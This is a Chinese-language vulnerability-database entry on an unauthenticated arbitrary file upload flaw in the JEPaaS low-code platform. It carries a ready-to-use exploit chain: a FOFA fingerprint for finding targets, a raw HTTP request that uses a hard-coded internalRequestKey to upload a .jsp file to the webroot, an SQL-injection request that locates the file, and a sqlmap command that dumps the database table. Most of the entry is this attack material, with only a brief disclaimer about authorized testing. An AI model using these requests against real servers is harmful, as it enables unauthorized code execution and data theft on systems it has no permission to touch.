---
title: JEPaaS低代码平台document/file 任意文件上传漏洞
cve: ''
severity: 高危
type: 文件上传
vendor: ''
product: JEPaaS低代码平台
published: '2024-11-18'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/4e9c0567-5301-4b1b-933e-c457f2f6965b
biupoc_url: https://poc.biu.life/ti/lqJvAKJj1nbuHl-w85xs87ppq2J2rbozjDTP2XrdDESAIGJ3M9Z17UoeL6KpYManWXCQlYB108ZTuIZqtLghcMRM_HgWRwtUi5rk0_yO75HLiZoRz8Q
references:
- https://github.com/zan8in/wy876-POC/blob/main/JEPaaS%E4%BD%8E%E4%BB%A3%E7%A0%81%E5%B9%B3%E5%8F%B0/JEPaaS%E4%BD%8E%E4%BB%A3%E7%A0%81%E5%B9%B3%E5%8F%B0document%E5%AD%98%E5%9C%A8%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E8%87%B4RCE%E6%BC%8F%E6%B4%9E.md
- https://www.secevery.com/toBugInfo?id=1828707518891454466
- https://github.com/Nriver/wy876-POC
- https://zhuanlan.zhihu.com/p/1932214870562047555
- https://www.gitlink.org.cn/dnrops/2024-HW-PocLib
- https://blog.csdn.net/BJ0808123/article/details/122996400
- https://github.com/k3ppf0r/2024-PocLib
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/JEPaaS%E4%BD%8E%E4%BB%A3%E7%A0%81%E5%B9%B3%E5%8F%B0/JEPaaS%E4%BD%8E%E4%BB%A3%E7%A0%81%E5%B9%B3%E5%8F%B0j_spring_security_check%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://github.com/zeroChen00/exp-poc
---

# JEPaaS低代码平台document/file 任意文件上传漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/lqJvAKJj1nbuHl-w85xs87ppq2J2rbozjDTP2XrdDESAIGJ3M9Z17UoeL6KpYManWXCQlYB108ZTuIZqtLghcMRM_HgWRwtUi5rk0_yO75HLiZoRz8Q) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：文件上传
- **影响产品**：JEPaaS低代码平台
- **收录日期**：2024-11-18
- **PoC 状态**：Public

## 描述

JEPaaS低代码平台document/file存在文件上传漏洞，未经身份验证的远程攻击者可利用内部默认的key参数绕过权限认证上传任意文件，获取服务器权限。

## PoC

```http
## JEPaaS低代码平台document存在文件上传致RCE漏洞

JEPaaS低代码开发平台开源版 旨在帮助企业快速实现信息化和数字化转型。该平台基于可视化开发环境，让软件开发人员和业务用户通过直观的可视化界面来构建应用程序 ，而不是传统的编写代码方式。用户可以在开发平台灵活各个图形化控件，以构建业务流程、逻辑和数据模型等所需的功能，必要时还可以添加自己的代码。该平台基于可视化开发环境，通过低代码拖拽式配置开发，大幅简化开发流程，提高开发效率。以其强大的功能和灵活性，适用于各种企业信息化管理系统的搭建，包括OA、ERP、CRM、HR等，并支持集团公司部署。JEPaaS低代码平台document/file存在文件上传漏洞，未经身份验证的远程攻击者可利用内部默认的key参数绕过权限认证上传任意文件，获取服务器权限。

## fofa

```
icon_hash="-999810473"
```

## poc

```
POST /je/document/file?bucket=webroot HTTP/1.1
Host: 
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:99.0) Gecko/20100101 Firefox/99.0
Accept: application/json, text/javascript, */*; q=0.01
Accept-Language: zh-CN,zh;q=0.8,zh-TW;q=0.7,zh-HK;q=0.5,en-US;q=0.3,en;q=0.2,
internalRequestKey: schedule_898901212
Content-Type: multipart/form-data; boundary=----21909179191068471382830692394
Connection: close
 
------21909179191068471382830692394
Content-Disposition: form-data; name="files"; filename="2214.jsp"
Content-Type: image/jpeg
 
123
------21909179191068471382830692394--
```

![image.png](https://sydgz2-1310358933.cos.ap-guangzhou.myqcloud.com/pic/202405300929469.png)

![image.png](https://sydgz2-1310358933.cos.ap-guangzhou.myqcloud.com/pic/202405300929751.png)

需要搭配sql注入跑出文件路径

### sql

```
POST /rbac/im/accessToTeanantInfo HTTP/1.1
Host: xxxxx
Accept-Language: zh-CN,zh;q=0.9
internalRequestKey: schedule_898901212
Upgrade-Insecure-Requests: 1
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Accept-Encoding: gzip, deflate
Cookie: je-local-lang=zh_CN; JSESSIONID=155BD0DA95609068A00408ACF1326C63
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 0

tenantId=1
```

```
sqlmap -r 2.txt --level 3 -D "jepaas" -T "je_document_file" --dump --fresh-queries
```
```

独立文件：[`pocs/2024/2024_jepaas低代码平台document-file-任意文件上传漏洞.http`](../../pocs/2024/2024_jepaas低代码平台document-file-任意文件上传漏洞.http)


## 参考链接

- 来源：https://stack.chaitin.com/vuldb/detail/4e9c0567-5301-4b1b-933e-c457f2f6965b
- https://github.com/zan8in/wy876-POC/blob/main/JEPaaS%E4%BD%8E%E4%BB%A3%E7%A0%81%E5%B9%B3%E5%8F%B0/JEPaaS%E4%BD%8E%E4%BB%A3%E7%A0%81%E5%B9%B3%E5%8F%B0document%E5%AD%98%E5%9C%A8%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E8%87%B4RCE%E6%BC%8F%E6%B4%9E.md
- https://www.secevery.com/toBugInfo?id=1828707518891454466
- https://github.com/Nriver/wy876-POC
- https://zhuanlan.zhihu.com/p/1932214870562047555
- https://www.gitlink.org.cn/dnrops/2024-HW-PocLib
- https://blog.csdn.net/BJ0808123/article/details/122996400
- https://github.com/k3ppf0r/2024-PocLib
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/JEPaaS%E4%BD%8E%E4%BB%A3%E7%A0%81%E5%B9%B3%E5%8F%B0/JEPaaS%E4%BD%8E%E4%BB%A3%E7%A0%81%E5%B9%B3%E5%8F%B0j_spring_security_check%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://github.com/zeroChen00/exp-poc
